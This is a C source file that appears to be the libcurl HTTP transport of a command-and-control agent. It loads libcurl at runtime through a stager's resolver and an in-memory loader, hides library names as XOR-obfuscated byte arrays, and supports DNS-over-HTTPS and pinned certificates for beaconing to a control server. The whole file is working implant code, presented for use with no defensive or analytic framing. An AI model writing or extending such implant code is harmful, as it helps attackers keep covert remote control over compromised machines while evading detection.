#define _POSIX_C_SOURCE 200809L
/*
 * transport_libcurl.c — http_poll over the host's libcurl.
 *
 * libcurl is resolved at runtime by the platform dependency resolver (the same mechanism the
 * freestanding stager uses), so there is no build-time dependency on curl.
 * libcurl also provides the TLS stack for an https URL. This transport is
 * selected with TRANSPORT=libcurl and supplies hp_http_perform() to the shared
 * http_poll state machine.
 */

#include "http_poll.h"

#include "obf.h"
#include "platform.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#ifdef C2_AGENT_TRACE
#define CURL_TRACE(...)                                                        \
  do {                                                                         \
    fprintf(stderr, __VA_ARGS__);                                              \
    fflush(stderr);                                                            \
  } while (0)
#else
#define CURL_TRACE(...)                                                        \
  do {                                                                         \
  } while (0)
#endif

/* ---- minimal libcurl ABI (values from <curl/curl.h>, stable) ---- */
typedef void CURL;
typedef long CURLcode;
typedef long CURLoption;
typedef long CURLINFO;
typedef struct curl_slist curl_slist;

struct curl_slist {
  char *data;
  struct curl_slist *next;
};

struct curl_blob {
  void *data;
  size_t len;
  unsigned int flags;
};

#define CURLOPTTYPE_LONG 0
#define CURLOPTTYPE_OBJECTPOINT 10000
#define CURLOPTTYPE_FUNCTIONPOINT 20000
#define CURLOPTTYPE_BLOB 40000

#define CURLOPT_WRITEDATA (CURLOPTTYPE_OBJECTPOINT + 1)
#define CURLOPT_URL (CURLOPTTYPE_OBJECTPOINT + 2)
#define CURLOPT_ERRORBUFFER (CURLOPTTYPE_OBJECTPOINT + 10)
#define CURLOPT_WRITEFUNCTION (CURLOPTTYPE_FUNCTIONPOINT + 11)
#define CURLOPT_TIMEOUT (CURLOPTTYPE_LONG + 13)
#define CURLOPT_POSTFIELDS (CURLOPTTYPE_OBJECTPOINT + 15)
#define CURLOPT_HTTPHEADER (CURLOPTTYPE_OBJECTPOINT + 23)
#define CURLOPT_POST (CURLOPTTYPE_LONG + 47)
#define CURLOPT_FOLLOWLOCATION (CURLOPTTYPE_LONG + 52)
#define CURLOPT_POSTFIELDSIZE (CURLOPTTYPE_LONG + 60)
#define CURLOPT_SSL_VERIFYPEER (CURLOPTTYPE_LONG + 64)
#define CURLOPT_CAINFO (CURLOPTTYPE_OBJECTPOINT + 65)
#define CURLOPT_CONNECTTIMEOUT (CURLOPTTYPE_LONG + 78)
#define CURLOPT_HTTPGET (CURLOPTTYPE_LONG + 80)
#define CURLOPT_SSL_VERIFYHOST (CURLOPTTYPE_LONG + 81)
#define CURLOPT_NOSIGNAL (CURLOPTTYPE_LONG + 99)
#define CURLOPT_DOH_URL (CURLOPTTYPE_OBJECTPOINT + 279)
#define CURLOPT_CAINFO_BLOB (CURLOPTTYPE_BLOB + 309)
#define CURL_BLOB_COPY 1
#define CURLINFO_RESPONSE_CODE 0x200002

#define CURLE_OK 0
#define CURL_GLOBAL_ALL 3

typedef size_t (*curl_write_cb)(char *, size_t, size_t, void *);
typedef CURL *(*curl_easy_init_fn)(void);
typedef CURLcode (*curl_easy_setopt_fn)(CURL *, CURLoption, ...);
typedef CURLcode (*curl_easy_perform_fn)(CURL *);
typedef void (*curl_easy_cleanup_fn)(CURL *);
typedef CURLcode (*curl_easy_getinfo_fn)(CURL *, CURLINFO, ...);
typedef curl_slist *(*curl_slist_append_fn)(curl_slist *, const char *);
typedef void (*curl_slist_free_all_fn)(curl_slist *);
typedef CURLcode (*curl_global_init_fn)(long);

/* libcurl is resolved once and kept for the process lifetime; the agent is
 * single-threaded, so no lock is needed. */
static struct {
  c2_lib lib;
  curl_easy_init_fn easy_init;
  curl_easy_setopt_fn easy_setopt;
  curl_easy_perform_fn easy_perform;
  curl_easy_cleanup_fn easy_cleanup;
  curl_easy_getinfo_fn easy_getinfo;
  curl_slist_append_fn slist_append;
  curl_slist_free_all_fn slist_free_all;
  int ready;
  int failed;
} g_curl;

static int curl_load(void) {
  if (g_curl.ready)
    return 0;
  if (g_curl.failed)
    return -1;

  static const uint8_t sonames_enc[] = {
      0x36, 0x33, 0x38, 0x39, 0x2f, 0x28, 0x36, 0x74, 0x29, 0x35, 0x74,
      0x6e, 0x5a, 0x36, 0x33, 0x38, 0x39, 0x2f, 0x28, 0x36, 0x74, 0x29,
      0x35, 0x74, 0x6f, 0x5a, 0x36, 0x33, 0x38, 0x39, 0x2f, 0x28, 0x36,
      0x74, 0x29, 0x35, 0x5a, 0x36, 0x33, 0x38, 0x39, 0x2f, 0x28, 0x36,
      0x77, 0x22, 0x6c, 0x6e, 0x74, 0x3e, 0x36, 0x36, 0x5a, 0x36, 0x33,
      0x38, 0x39, 0x2f, 0x28, 0x36, 0x74, 0x3e, 0x36, 0x36, 0x5a,
  };
  char sonames_buf[128];
  const char *sonames[5];
  size_t sonames_count = c2_obf_list(sonames_enc, sizeof(sonames_enc),
                                     sonames_buf, sizeof(sonames_buf), sonames,
                                     sizeof(sonames) / sizeof(sonames[0]));
  for (size_t i = 0; i < sonames_count; i++) {
    if (c2_lib_open(&g_curl.lib, sonames[i]) == 0)
      break;
  }
  if (g_curl.lib.handle == NULL) {
    /* The in-memory mapper cannot reproduce ELF TLS, which the TLS backend
     * behind a distro libcurl (gnutls) needs. libcurl is a host library, so
     * the host loader is the fallback. */
    for (size_t i = 0; i < sonames_count; i++) {
      if (c2_lib_open_host(&g_curl.lib, sonames[i]) == 0)
        break;
    }
  }
  if (g_curl.lib.handle == NULL)
    goto fail;

#define LOAD(field, name)                                                      \
  do {                                                                         \
    void *p_ = c2_lib_sym(&g_curl.lib, name);                                  \
    if (p_ == NULL)                                                            \
      goto fail;                                                               \
    memcpy(&g_curl.field, &p_, sizeof(p_));                                    \
  } while (0)
  LOAD(easy_init, "curl_easy_init");
  LOAD(easy_setopt, "curl_easy_setopt");
  LOAD(easy_perform, "curl_easy_perform");
  LOAD(easy_cleanup, "curl_easy_cleanup");
  LOAD(easy_getinfo, "curl_easy_getinfo");
  LOAD(slist_append, "curl_slist_append");
  LOAD(slist_free_all, "curl_slist_free_all");
#undef LOAD

  curl_global_init_fn global_init =
      (curl_global_init_fn)c2_lib_sym(&g_curl.lib, "curl_global_init");
  if (global_init != NULL) {
    CURLcode grc = global_init(CURL_GLOBAL_ALL);
    CURL_TRACE("[libcurl] global_init=%ld\n", (long)grc);
    if ((int)grc != 0)
      goto fail;
  }

  g_curl.ready = 1;
  return 0;

fail:
  c2_lib_close(&g_curl.lib);
  g_curl.failed = 1;
  return -1;
}

/*
 * The gnutls build of libcurl rejects CURLOPT_CAINFO_BLOB, and CURLOPT_CAINFO
 * needs a path. Write the PEM to a private temporary file for that backend;
 * the caller unlinks it after the transfer.
 */
static int ca_file_write(const c2_str *pem, char *path, size_t cap) {
  const char *dir = getenv("TMPDIR");
  if (dir == NULL || dir[0] == '\0')
    dir = "/tmp";
  int n = snprintf(path, cap, "%s/.ca-XXXXXX", dir);
  if (n < 0 || (size_t)n >= cap)
    return -1;
  int fd = mkstemp(path);
  if (fd < 0)
    return -1;
  size_t off = 0;
  while (off < pem->len) {
    ssize_t w = write(fd, (const char *)pem->ptr + off, pem->len - off);
    if (w <= 0) {
      close(fd);
      unlink(path);
      path[0] = '\0';
      return -1;
    }
    off += (size_t)w;
  }
  close(fd);
  return 0;
}

typedef struct {
  uint8_t *buf;
  size_t len;
  size_t cap;
} resp_buf;

static size_t write_cb(char *ptr, size_t size, size_t nmemb, void *ud) {
  size_t total = size * nmemb;
  resp_buf *r = (resp_buf *)ud;
  if (r->len + total > r->cap)
    return 0; /* abort: over the cap */
  memcpy(r->buf + r->len, ptr, total);
  r->len += total;
  return total;
}

c2_status hp_http_perform(const hp_http_request *req) {
  if (req == NULL || req->url == NULL || req->method == NULL ||
      req->resp == NULL || req->resp_len == NULL || req->status == NULL)
    return C2_ERR_ARG;
  if (curl_load() != 0)
    return C2_ERR_UNSUPPORTED;

  CURL *easy = g_curl.easy_init();
  if (easy == NULL) {
    CURL_TRACE("[libcurl] easy_init returned NULL\n");
    return C2_ERR_IO;
  }

  curl_slist *headers = NULL;
  for (size_t i = 0; i < req->header_count; i++) {
    curl_slist *nl = g_curl.slist_append(headers, req->headers[i]);
    if (nl != NULL)
      headers = nl;
  }

  resp_buf rb = {req->resp, 0, req->resp_cap};
  char errbuf[256];
  errbuf[0] = '\0';
  g_curl.easy_setopt(easy, CURLOPT_ERRORBUFFER, errbuf);
  g_curl.easy_setopt(easy, CURLOPT_URL, req->url);
  g_curl.easy_setopt(easy, CURLOPT_HTTPHEADER, headers);
  g_curl.easy_setopt(easy, CURLOPT_WRITEFUNCTION, write_cb);
  g_curl.easy_setopt(easy, CURLOPT_WRITEDATA, &rb);
  g_curl.easy_setopt(easy, CURLOPT_FOLLOWLOCATION, 0L);
  g_curl.easy_setopt(easy, CURLOPT_NOSIGNAL, 1L);
  g_curl.easy_setopt(easy, CURLOPT_CONNECTTIMEOUT, 10L);
  g_curl.easy_setopt(easy, CURLOPT_TIMEOUT,
                     req->timeout_s > 0 ? req->timeout_s : 30L);
  g_curl.easy_setopt(easy, CURLOPT_SSL_VERIFYPEER, 1L);
  g_curl.easy_setopt(easy, CURLOPT_SSL_VERIFYHOST, 2L);
  char ca_path[256] = "";
  if (req->ca_pem != NULL && req->ca_pem->ptr != NULL && req->ca_pem->len > 0) {
    struct curl_blob blob = {(void *)req->ca_pem->ptr, req->ca_pem->len,
                             CURL_BLOB_COPY};
    if (g_curl.easy_setopt(easy, CURLOPT_CAINFO_BLOB, &blob) != CURLE_OK &&
        ca_file_write(req->ca_pem, ca_path, sizeof(ca_path)) == 0)
      g_curl.easy_setopt(easy, CURLOPT_CAINFO, ca_path);
  }
  if (req->doh_server != NULL && req->doh_server->ptr != NULL &&
      req->doh_server->len > 0) {
    char doh_url[512];
    if (req->doh_server->len >= sizeof(doh_url)) {
      g_curl.easy_cleanup(easy);
      g_curl.slist_free_all(headers);
      return C2_ERR_OVERFLOW;
    }
    memcpy(doh_url, req->doh_server->ptr, req->doh_server->len);
    doh_url[req->doh_server->len] = '\0';
    if (g_curl.easy_setopt(easy, CURLOPT_DOH_URL, doh_url) != CURLE_OK) {
      g_curl.easy_cleanup(easy);
      g_curl.slist_free_all(headers);
      if (ca_path[0] != '\0')
        unlink(ca_path);
      return C2_ERR_UNSUPPORTED;
    }
  }

  if (strcmp(req->method, "GET") == 0) {
    g_curl.easy_setopt(easy, CURLOPT_HTTPGET, 1L);
  } else {
    g_curl.easy_setopt(easy, CURLOPT_POST, 1L);
    g_curl.easy_setopt(easy, CURLOPT_POSTFIELDS,
                       req->body ? (const char *)req->body : "");
    g_curl.easy_setopt(easy, CURLOPT_POSTFIELDSIZE, (long)req->body_len);
  }

  CURLcode rc = g_curl.easy_perform(easy);
  long code = 0;
  g_curl.easy_getinfo(easy, CURLINFO_RESPONSE_CODE, &code);
  g_curl.easy_cleanup(easy);
  g_curl.slist_free_all(headers);
  if (ca_path[0] != '\0')
    unlink(ca_path);
  CURL_TRACE("[libcurl] %s %s rc=%ld http=%ld err=%s\n", req->method, req->url,
             (long)rc, code, errbuf);

  if (rc != CURLE_OK)
    return C2_ERR_IO;
  *req->status = code;
  *req->resp_len = rb.len;
  return C2_OK;
}

const char *c2_transport_name(void) {
  return "libcurl";
}
